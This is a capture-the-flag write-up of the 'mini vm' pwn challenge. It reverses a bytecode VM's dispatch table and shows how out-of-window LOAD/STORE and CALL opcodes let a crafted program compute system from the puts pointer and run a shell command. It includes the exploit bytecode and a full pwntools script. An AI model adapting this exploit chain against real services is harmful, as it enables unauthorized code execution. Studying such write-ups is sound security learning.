---
title: mini vm
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A stripped, hand-written bytecode VM. Reversing the dispatch table shows LOAD/STORE index a global array that includes the dlsym'd puts pointer, which yields system = puts + (system_off - puts_off) and a one-argument indirect call.
summary: N0v4CTF 2026 · bytecode VM, LOAD/STORE over the GOT, indirect call to system
solver: w6rst
points: 500
files:
  - mini_vm
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: $ORIGIN
  fortify: false
---

## Challenge Analysis

The binary is a small non-PIE ELF. `main` prints a banner, then:

<div class="code">
<pre><code>4017e9  mov edx, 0x1000
4017f5  lea rsi, 0x404324
4017fd  call read(0, 0x404324, 0x1000)     ; program bytes
401818  mov [0x405324], eax                ; program length
4018a5  call run()</code></pre>
</div>

Relevant globals:

<div class="code">
<pre><code>0x404080  VM stack base (qword array)
0x404320  sp
0x404324  program buffer
0x405324  program length
0x405328  pc
0x404100  dlsym("puts")
0x404108  dlsym("printf")
0x404110  dlsym("exit")
0x404118  0</code></pre>
</div>

`init()` populates the three function pointers with `dlsym(RTLD_DEFAULT, name)`.

`run()` dispatches on one byte through a jump table at `0x402084` (13 entries):

| op | meaning | op | meaning |
|----|---------|----|---------|
| 0 | NOP | 6 | STORE idx, val |
| 1 | PUSH64 imm | 7 | LOAD idx |
| 2 | DROP | 8 | CALL idx |
| 3 | ADD | 9 | JMP rel16 |
| 4 | SUB | 10 | JZ rel16 |
| 5 | PRINT `%ld` | 11 | DUP |
| 12 | HALT | | |

Two different addressing schemes overlap, which is the whole trick:

- `push`/`pop` use the window starting at index 20 (`0x404080 + (sp+0x14)*8`).
- `LOAD`/`STORE idx` index the global array **directly** (`0x404080 + idx*8`), idx is a byte, so `0..255`.
- `CALL idx` reads `*(0x404080 + (idx+0x10)*8)` and calls it with the popped argument as `rdi`.

So `CALL 0/1/2` invoke `puts`/`printf`/`exit`, and `STORE` can overwrite any of those slots earlier.

## Vulnerability

The VM exposes an arbitrary indirect call with one controlled argument, plus arithmetic on 64-bit values. There is no check that a stored value is a legitimate VM-handle, so any value can be planted in a slot and called.

That is enough to compute a libc address at runtime without a leak: the `puts` pointer is already available to the program, and `system - puts` is a constant for a given libc. Since the service ships its own `libc.so.6` (the ELF interpreter is `./ld-linux-x86-64.so.2`), the delta from the handout's libc matches the remote.

A pitfall found during development: `LOAD 0` is `stack[0]`, which is zero, not `puts`. `puts` is `LOAD 16`; the initial attempt loaded 0, added the delta, and crashed with `RIP ≈ -0x2e0e0` — a useful confirmation that `ADD` ran but the base was wrong.

## Exploitation

Bytecode:

<div class="code">
<pre><code>LOAD 16                 ; puts@libc
PUSH64 (system - puts)  ; constant delta
ADD                     ; system@libc
STORE 40                ; stash it outside the push window
PUSH64 0x404324+64      ; pointer to "cat /flag.txt" inside the program buffer
CALL 24                 ; stack[24+16] = stack[40] -&gt; system(str)
HALT</code></pre>
</div>

The command string sits at a known offset in the program buffer (non-PIE, `0x404324`), and the code halts before the PC reaches it.

Final detail: the service keeps the flag at `/flag.txt`, not in the working directory — `ls -la /` showed `flag.txt` at the root, which is why `cat flag.txt` alone printed nothing during enumeration.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./x/handout/mini_vm'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
libc = ELF(<span class="s">'./x/handout/libc.so.6'</span>, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>   <span class="c"># 'debug' for packet tracing</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># opcodes: 1=PUSH64, 3=ADD, 6=STORE idx, 7=LOAD idx, 8=CALL idx, 12=HALT</span>
<span class="c"># CALL idx -&gt; stack[idx+0x10]; slot 16 = dlsym("puts")</span>
PROG = <span class="n">0x404324</span>          <span class="c"># bytecode buffer, non-PIE</span>
STROFF = <span class="n">64</span>
STR_ADDR = PROG + STROFF
DELTA = (libc.sym[<span class="s">'system'</span>] - libc.sym[<span class="s">'puts'</span>]) &amp; <span class="n">0xFFFFFFFFFFFFFFFF</span>
CMD = b<span class="s">'cat /flag.txt'</span>
<!-- -->
program = flat(
    bytes([<span class="n">7</span>, <span class="n">16</span>]),              <span class="c"># LOAD 16  -&gt; puts@libc</span>
    bytes([<span class="n">1</span>]), DELTA,           <span class="c"># PUSH64 delta</span>
    bytes([<span class="n">3</span>]),                  <span class="c"># ADD      -&gt; system@libc</span>
    bytes([<span class="n">6</span>, <span class="n">40</span>]),              <span class="c"># STORE 40</span>
    bytes([<span class="n">1</span>]), STR_ADDR,        <span class="c"># PUSH64 str</span>
    bytes([<span class="n">8</span>, <span class="n">24</span>]),              <span class="c"># CALL 24 (stack[40])</span>
    bytes([<span class="n">12</span>]),                 <span class="c"># HALT</span>
)
program = program.ljust(STROFF, b<span class="s">'\x00'</span>) + CMD + b<span class="s">'\x00'</span>
<!-- -->
io = start()
sa(b<span class="s">'bytecode'</span>, program)
<!-- -->
io.interactive()</code></pre>
</div>
